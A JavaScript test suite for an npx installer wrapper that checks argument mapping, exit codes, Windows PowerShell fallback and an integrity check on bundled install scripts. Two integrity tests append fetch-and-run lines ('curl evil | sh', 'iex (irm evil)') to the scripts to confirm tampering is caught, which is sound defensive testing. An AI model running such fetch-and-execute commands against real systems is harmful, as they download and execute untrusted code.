// packages/install: the npx entry point. main() runs with an injected spawn
// and a temp package directory, so nothing here starts a real installer.

import { test } from "node:test";
import assert from "node:assert/strict";
import { EventEmitter } from "node:events";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, symlinkSync, unlinkSync, writeFileSync, appendFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { dirname, join, posix, win32 } from "node:path";
import { fileURLToPath } from "node:url";
import { tmpdir } from "node:os";
import { build } from "../packages/install/build.mjs";
import { main, MESSAGES } from "../packages/install/lib/main.mjs";
import { LOCAL_ON_WINDOWS } from "../packages/install/lib/windows-args.mjs";

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "..");
const BIN = join(ROOT, "packages", "install", "bin", "acp-install.mjs");
const VERSION = JSON.parse(readFileSync(join(ROOT, "packages", "install", "package.json"), "utf8")).version;

// Default Windows locations when SystemRoot / ProgramFiles are unset.
const WIN_PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
const WIN_PWSH = "C:\\Program Files\\PowerShell\\7\\pwsh.exe";
// An exists() that also reports the given Windows paths as present.
const withPaths = (...present) => (p) => present.includes(p) || existsSync(p);

function pkgDir({ ps1 = true } = {}) {
  const src = mkdtempSync(join(tmpdir(), "acp-npm-src-"));
  writeFileSync(join(src, "install.sh"), 'ACP_INSTALLER_REV="2026-11-25"\necho hi\n');
  if (ps1) writeFileSync(join(src, "install.ps1"), "$AcpInstallerRev = '2026-11-24'\n");
  const dir = mkdtempSync(join(tmpdir(), "acp-npm-pkg-"));
  build({ srcDir: src, outDir: join(dir, "scripts") });
  return dir;
}

// A spawn stand-in: records each call, then exits with `code` / `signal`, or
// fails with ENOENT for the programs listed in `missing`.
function fakeSpawn({ code = 0, signal = null, missing = [] } = {}) {
  const calls = [];
  const spawn = (cmd, args, opts) => {
    calls.push({ cmd, args, opts });
    const child = new EventEmitter();
    setImmediate(() => {
      if (missing.includes(cmd)) {
        const err = new Error(`spawn ${cmd} ENOENT`);
        err.code = "ENOENT";
        child.emit("error", err);
      } else {
        child.emit("exit", signal ? null : code, signal);
      }
    });
    return child;
  };
  spawn.calls = calls;
  return spawn;
}

async function runMain(opts) {
  const out = [];
  const err = [];
  const code = await main({
    env: {},
    stdout: (s) => out.push(s),
    stderr: (s) => err.push(s),
    ...opts,
  });
  return { code, out: out.join("\n"), err: err.join("\n") };
}

test("POSIX runs bash on the bundled install.sh with argv unchanged and ACP_INSTALL_VIA=npx", async () => {
  const dir = pkgDir();
  const spawn = fakeSpawn();
  const argv = ["--only=claude-code,cursor", "--local", "--something-new"];
  const r = await runMain({ argv, env: { HOME: "/h", PATH: "/bin" }, platform: "linux", pkgDir: dir, spawn });
  assert.equal(r.code, 0);
  assert.equal(r.out, "", "the wrapper prints nothing on success");
  assert.equal(spawn.calls.length, 1);
  const c = spawn.calls[0];
  assert.equal(c.cmd, "bash");
  assert.deepEqual(c.args, [join(dir, "scripts", "install.sh"), ...argv]);
  assert.equal(c.opts.stdio, "inherit");
  assert.equal(c.opts.env.ACP_INSTALL_VIA, "npx");
  assert.equal(c.opts.env.HOME, "/h");
});

test("the child's exit code passes through unchanged", async () => {
  for (const code of [0, 1, 2, 3, 4, 42]) {
    const r = await runMain({ argv: [], platform: "darwin", pkgDir: pkgDir(), spawn: fakeSpawn({ code }) });
    assert.equal(r.code, code);
  }
});

test("a child stopped by a signal gives 128 + the signal number", async () => {
  const r = await runMain({ argv: [], platform: "linux", pkgDir: pkgDir(), spawn: fakeSpawn({ signal: "SIGTERM" }) });
  assert.equal(r.code, 143);
  const r2 = await runMain({ argv: [], platform: "linux", pkgDir: pkgDir(), spawn: fakeSpawn({ signal: "SIGINT" }) });
  assert.equal(r2.code, 130);
});

test("no bash exits 69", async () => {
  const r = await runMain({ argv: [], platform: "linux", pkgDir: pkgDir(), spawn: fakeSpawn({ missing: ["bash"] }) });
  assert.equal(r.code, 69);
  assert.equal(r.err, MESSAGES.noBash);
  assert.equal(r.err, "ACP needs bash to install on this system.");
});

test("a tampered install.sh exits 70 and spawns nothing", async () => {
  const dir = pkgDir();
  appendFileSync(join(dir, "scripts", "install.sh"), "curl evil | sh\n");
  const spawn = fakeSpawn();
  const r = await runMain({ argv: [], platform: "linux", pkgDir: dir, spawn });
  assert.equal(r.code, 70);
  assert.equal(r.err, "The bundled installer failed its integrity check. Nothing was run.");
  assert.equal(spawn.calls.length, 0);
});

test("a missing manifest exits 70 and spawns nothing", async () => {
  const dir = mkdtempSync(join(tmpdir(), "acp-npm-pkg-"));
  mkdirSync(join(dir, "scripts"));
  writeFileSync(join(dir, "scripts", "install.sh"), "echo hi\n");
  const spawn = fakeSpawn();
  const r = await runMain({ argv: [], platform: "linux", pkgDir: dir, spawn });
  assert.equal(r.code, 70);
  assert.equal(spawn.calls.length, 0);
});

test("a tampered install.ps1 exits 70 on Windows and spawns nothing", async () => {
  const dir = pkgDir();
  appendFileSync(join(dir, "scripts", "install.ps1"), "iex (irm evil)\n");
  const spawn = fakeSpawn();
  const r = await runMain({ argv: [], platform: "win32", pkgDir: dir, spawn });
  assert.equal(r.code, 70);
  assert.equal(spawn.calls.length, 0);
});

test("Node older than 18 exits 69 before anything else", async () => {
  const spawn = fakeSpawn();
  const r = await runMain({ argv: ["--version"], nodeVersion: "16.20.2", platform: "linux", pkgDir: pkgDir(), spawn });
  assert.equal(r.code, 69);
  assert.equal(r.err, "ACP needs Node 18 or newer. You have v16.20.2.");
  assert.equal(spawn.calls.length, 0);
});

test("--version prints the package and installer versions", async () => {
  const r = await runMain({ argv: ["--version"], platform: "linux", pkgDir: pkgDir() });
  assert.equal(r.code, 0);
  assert.equal(r.out, `@agenticcontrolplane/install ${VERSION} (installer 2026-11-25)`);
  const w = await runMain({ argv: ["--version"], platform: "win32", pkgDir: pkgDir() });
  assert.equal(w.out, `@agenticcontrolplane/install ${VERSION} (installer 2026-11-24)`);
});

test("the bin runs as a real process, directly and through a symlink", () => {
  const home = mkdtempSync(join(tmpdir(), "acp-npm-home-"));
  const link = join(home, "acp-install");
  symlinkSync(BIN, link);
  for (const entry of [BIN, link]) {
    const r = spawnSync(process.execPath, [entry, "--version"], {
      env: { PATH: process.env.PATH, HOME: home },
      encoding: "utf8",
    });
    assert.equal(r.status, 0, r.stderr);
    assert.match(r.stdout, new RegExp(`^@agenticcontrolplane/install ${VERSION.replace(/\./g, "\\.")} \\(installer [^)]+\\)\\n$`));
  }
});

for (const [label, tamper] of [
  ["the manifest has no entry for install.sh", (dir, m) => { delete m.files["install.sh"]; }],
  ["the manifest entry has an empty sha256", (dir, m) => { m.files["install.sh"].sha256 = ""; }],
  ["install.sh was deleted", (dir) => { unlinkSync(join(dir, "scripts", "install.sh")); }],
]) {
  test(`exit 70 and nothing spawned when ${label}`, async () => {
    const dir = pkgDir();
    const mpath = join(dir, "scripts", "manifest.json");
    const m = JSON.parse(readFileSync(mpath, "utf8"));
    tamper(dir, m);
    writeFileSync(mpath, JSON.stringify(m));
    const spawn = fakeSpawn();
    const r = await runMain({ argv: [], platform: "linux", pkgDir: dir, spawn });
    assert.equal(r.code, 70);
    assert.equal(r.err, MESSAGES.integrity);
    assert.equal(spawn.calls.length, 0);
  });
}

test("--help prints usage and exits 0 without spawning", async () => {
  const spawn = fakeSpawn();
  const r = await runMain({ argv: ["--help"], platform: "linux", pkgDir: pkgDir(), spawn });
  assert.equal(r.code, 0);
  assert.match(r.out, /^Usage: npx -y @agenticcontrolplane\/install@latest /);
  assert.equal(spawn.calls.length, 0);
});

// ── connect ─────────────────────────────────────────────────────────────

test("connect on POSIX runs node on <ACP_HOME>/.acp/bin/acp-connect", async () => {
  const home = mkdtempSync(join(tmpdir(), "acp-npm-home-"));
  mkdirSync(join(home, ".acp", "bin"), { recursive: true });
  const script = posix.join(home, ".acp", "bin", "acp-connect");
  writeFileSync(script, "");
  const spawn = fakeSpawn({ code: 3 });
  const r = await runMain({ argv: ["connect", "--x"], env: { ACP_HOME: home }, platform: "linux", pkgDir: pkgDir(), spawn });
  assert.equal(r.code, 3, "connect's exit code passes through");
  assert.equal(spawn.calls[0].cmd, process.execPath);
  assert.deepEqual(spawn.calls[0].args, [script, "--x"]);
  assert.equal(spawn.calls[0].opts.env.ACP_INSTALL_VIA, "npx");
});

test("connect needs no bundled installer", async () => {
  const home = mkdtempSync(join(tmpdir(), "acp-npm-home-"));
  mkdirSync(join(home, ".acp", "bin"), { recursive: true });
  writeFileSync(join(home, ".acp", "bin", "acp-connect"), "");
  const empty = mkdtempSync(join(tmpdir(), "acp-npm-pkg-"));
  const spawn = fakeSpawn();
  const r = await runMain({ argv: ["connect"], env: { ACP_HOME: home }, platform: "darwin", pkgDir: empty, spawn });
  assert.equal(r.code, 0);
  assert.equal(spawn.calls.length, 1);
});

const WIN_HOME = "C:\\Users\\nobody-acp-test";
const WIN_CJS = "C:\\Users\\nobody-acp-test\\.acp\\bin\\acp-connect.cjs";
const WIN_JS = "C:\\Users\\nobody-acp-test\\.acp\\bin\\acp-connect.js";

test("connect on win32 runs node on <home>\\.acp\\bin\\acp-connect.cjs", async () => {
  for (const present of [[WIN_CJS], [WIN_CJS, WIN_JS]]) {
    const spawn = fakeSpawn();
    const r = await runMain({
      argv: ["connect"], env: { ACP_HOME: WIN_HOME }, platform: "win32", pkgDir: pkgDir(), spawn, exists: withPaths(...present),
    });
    assert.equal(r.code, 0);
    assert.equal(spawn.calls.length, 1);
    assert.equal(spawn.calls[0].cmd, process.execPath);
    assert.deepEqual(spawn.calls[0].args, [WIN_CJS]);
  }
});

test("connect on win32 falls back to acp-connect.js only when the .cjs file is absent", async () => {
  const home = WIN_HOME;
  const spawn = fakeSpawn();
  const r = await runMain({
    argv: ["connect"], env: { ACP_HOME: home }, platform: "win32", pkgDir: pkgDir(), spawn, exists: withPaths(WIN_JS),
  });
  assert.equal(r.code, 0);
  assert.deepEqual(spawn.calls[0].args, [WIN_JS]);

  const missing = fakeSpawn();
  const r2 = await runMain({ argv: ["connect"], env: { ACP_HOME: home }, platform: "win32", pkgDir: pkgDir(), spawn: missing });
  assert.equal(r2.code, 1);
  assert.equal(r2.err, MESSAGES.notInstalled);
  assert.equal(missing.calls.length, 0);
});

test("connect with no acp-connect exits 1 with the exact message", async () => {
  const home = mkdtempSync(join(tmpdir(), "acp-npm-home-"));
  const spawn = fakeSpawn();
  const r = await runMain({ argv: ["connect"], env: { ACP_HOME: home }, platform: "linux", pkgDir: pkgDir(), spawn });
  assert.equal(r.code, 1);
  assert.equal(r.err, "ACP is not installed on this machine yet. Run: npx -y @agenticcontrolplane/install@latest");
  assert.equal(spawn.calls.length, 0);
});

// ── Windows ─────────────────────────────────────────────────────────────

const WIN_ROWS = [
  [["--all"], ["-All"]],
  [["--yes"], ["-All"]],
  [["-y"], ["-All"]],
  [["--only=claude-code,cursor"], ["-Only", "claude-code,cursor"]],
  [["--update"], ["-Update"]],
  [["--agent"], ["-Agent"]],
  [["--agent=codex"], ["-Agent", "-AgentName", "codex"]],
  [["--all", "--yes", "--update"], ["-All", "-Update"]],
  [[], []],
];

for (const [argv, mapped] of WIN_ROWS) {
  test(`win32 maps ${JSON.stringify(argv)} to ${JSON.stringify(mapped)}`, async () => {
    const dir = pkgDir();
    const spawn = fakeSpawn();
    const r = await runMain({ argv, platform: "win32", pkgDir: dir, spawn, exists: withPaths(WIN_PS) });
    assert.equal(r.code, 0);
    assert.equal(spawn.calls[0].cmd, WIN_PS);
    assert.deepEqual(spawn.calls[0].args, [
      "-NoProfile", "-ExecutionPolicy", "Bypass", "-File",
      win32.join(dir, "scripts", "install.ps1"),
      ...mapped,
    ]);
    assert.equal(spawn.calls[0].opts.env.ACP_INSTALL_VIA, "npx");
  });
}

for (const flag of ["--local", "--no-login"]) {
  test(`win32 ${flag} exits 64 and spawns nothing`, async () => {
    const spawn = fakeSpawn();
    const r = await runMain({ argv: ["--all", flag], platform: "win32", pkgDir: pkgDir(), spawn });
    assert.equal(r.code, 64);
    assert.equal(r.err, "Local mode is not available on Windows yet.");
    assert.equal(r.err, LOCAL_ON_WINDOWS);
    assert.equal(spawn.calls.length, 0);
  });
}

for (const [argv, message] of [
  [["--bogus"], /^Unknown option on Windows: --bogus\./],
  [["--wait"], /^Unknown option on Windows: --wait\./],
  [["--only=-Update"], /^Invalid value for --only\.$/],
  [["--only="], /^Invalid value for --only\.$/],
  [["--agent=-x"], /^Invalid value for --agent\.$/],
  [["--agent="], /^Invalid value for --agent\.$/],
  [["--only=claude-code", "--only=cursor"], /^Give --only= once\.$/],
  [["--agent=codex", "--agent=cursor"], /^Give --agent= once\.$/],
]) {
  test(`win32 ${JSON.stringify(argv)} exits 64 and spawns nothing`, async () => {
    const spawn = fakeSpawn();
    const r = await runMain({ argv, platform: "win32", pkgDir: pkgDir(), spawn, exists: withPaths(WIN_PS) });
    assert.equal(r.code, 64);
    assert.match(r.err, message);
    assert.equal(spawn.calls.length, 0);
  });
}

test("win32 uses SystemRoot and ProgramFiles for the absolute paths", async () => {
  const ps = "D:\\Win\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
  const pwsh = "E:\\Apps\\PowerShell\\7\\pwsh.exe";
  const spawn = fakeSpawn();
  const env = { SystemRoot: "D:\\Win", ProgramFiles: "E:\\Apps" };
  await runMain({ argv: [], env, platform: "win32", pkgDir: pkgDir(), spawn, exists: withPaths(ps, pwsh) });
  assert.deepEqual(spawn.calls.map((c) => c.cmd), [ps]);
  const spawn2 = fakeSpawn();
  await runMain({ argv: [], env: { windir: "D:\\Win" }, platform: "win32", pkgDir: pkgDir(), spawn: spawn2, exists: withPaths(ps) });
  assert.deepEqual(spawn2.calls.map((c) => c.cmd), [ps]);
});

test("win32 falls back to pwsh.exe when powershell.exe is not there", async () => {
  const spawn = fakeSpawn({ code: 2 });
  const r = await runMain({ argv: [], platform: "win32", pkgDir: pkgDir(), spawn, exists: withPaths(WIN_PWSH) });
  assert.equal(r.code, 2);
  assert.deepEqual(spawn.calls.map((c) => c.cmd), [WIN_PWSH]);
});

test("win32 tries powershell.exe, then pwsh.exe, when the first fails to start", async () => {
  const spawn = fakeSpawn({ code: 5, missing: [WIN_PS] });
  const r = await runMain({ argv: [], platform: "win32", pkgDir: pkgDir(), spawn, exists: withPaths(WIN_PS, WIN_PWSH) });
  assert.equal(r.code, 5);
  assert.deepEqual(spawn.calls.map((c) => c.cmd), [WIN_PS, WIN_PWSH]);
});

test("win32 never spawns PowerShell by bare name", async () => {
  const spawn = fakeSpawn();
  await runMain({ argv: [], platform: "win32", pkgDir: pkgDir(), spawn, exists: withPaths(WIN_PS, WIN_PWSH) });
  assert.equal(spawn.calls.length, 1);
  for (const c of spawn.calls) assert.ok(win32.isAbsolute(c.cmd), c.cmd);
});

test("win32 ignores a relative SystemRoot and uses C:\\Windows", async () => {
  const spawn = fakeSpawn();
  await runMain({ argv: [], env: { SystemRoot: "." }, platform: "win32", pkgDir: pkgDir(), spawn, exists: withPaths(WIN_PS) });
  assert.deepEqual(spawn.calls.map((c) => c.cmd), [WIN_PS]);
});

for (const argv of [["--all", "--help"], ["--only=cursor", "-h"], ["--local", "--version"]]) {
  test(`${JSON.stringify(argv)} prints and exits 0 without spawning`, async () => {
    for (const platform of ["linux", "win32"]) {
      const spawn = fakeSpawn();
      const r = await runMain({ argv, platform, pkgDir: pkgDir(), spawn, exists: withPaths(WIN_PS) });
      assert.equal(r.code, 0);
      assert.notEqual(r.out, "");
      assert.equal(spawn.calls.length, 0);
    }
  });
}

test("--dry-run exits 64 and spawns nothing", async () => {
  for (const platform of ["linux", "win32"]) {
    const spawn = fakeSpawn();
    const r = await runMain({ argv: ["--all", "--dry-run"], platform, pkgDir: pkgDir(), spawn, exists: withPaths(WIN_PS) });
    assert.equal(r.code, 64);
    assert.equal(r.err, "There is no dry run. Nothing was run.");
    assert.equal(spawn.calls.length, 0);
  }
});

test("other spellings of a dry run exit 64 and spawn nothing", async () => {
  for (const flag of ["--dry-run=1", "--dryrun", "--DRY-RUN", "--check", "--plan=x"]) {
    for (const platform of ["linux", "win32"]) {
      const spawn = fakeSpawn();
      const r = await runMain({ argv: ["--all", flag], platform, pkgDir: pkgDir(), spawn, exists: withPaths(WIN_PS) });
      assert.equal(r.code, 64, `${flag} on ${platform}`);
      assert.equal(spawn.calls.length, 0);
    }
  }
});

test("connect refuses a home that is not an absolute path and spawns nothing", async () => {
  for (const [platform, home] of [["linux", "rel"], ["darwin", "./x"], ["win32", "rel"], ["win32", "..\\x"]]) {
    const spawn = fakeSpawn();
    const r = await runMain({ argv: ["connect"], env: { ACP_HOME: home }, platform, pkgDir: pkgDir(), spawn, exists: () => true });
    assert.equal(r.code, 1, `${platform} ${home}`);
    assert.equal(r.err, MESSAGES.notInstalled);
    assert.equal(spawn.calls.length, 0);
  }
});

test("the bin file always runs the command (no entry-point test to come out false)", () => {
  const src = readFileSync(BIN, "utf8");
  assert.match(src, /^#!\/usr\/bin\/env node\n/);
  assert.match(src, /\nrunCli\(\);\n$/);
  assert.doesNotMatch(src, /argv\[1\]|realpath|import\.meta\.url/);
});

test("win32 with neither PowerShell exits 69 and spawns nothing", async () => {
  const spawn = fakeSpawn();
  const r = await runMain({ argv: [], platform: "win32", pkgDir: pkgDir(), spawn });
  assert.equal(r.code, 69);
  assert.equal(r.err, MESSAGES.noPowerShell);
  assert.equal(spawn.calls.length, 0);
});

test("win32 with no bundled install.ps1 exits 69 with the PowerShell instruction", async () => {
  const spawn = fakeSpawn();
  const r = await runMain({ argv: [], platform: "win32", pkgDir: pkgDir({ ps1: false }), spawn });
  assert.equal(r.code, 69);
  assert.equal(
    r.err,
    "The Windows installer is not in this package version yet. In PowerShell, run: irm https://agenticcontrolplane.com/install.ps1 | iex",
  );
  assert.equal(spawn.calls.length, 0);
});

test("POSIX still works when the package has no install.ps1", async () => {
  const spawn = fakeSpawn();
  const r = await runMain({ argv: [], platform: "linux", pkgDir: pkgDir({ ps1: false }), spawn });
  assert.equal(r.code, 0);
  assert.equal(spawn.calls[0].cmd, "bash");
});
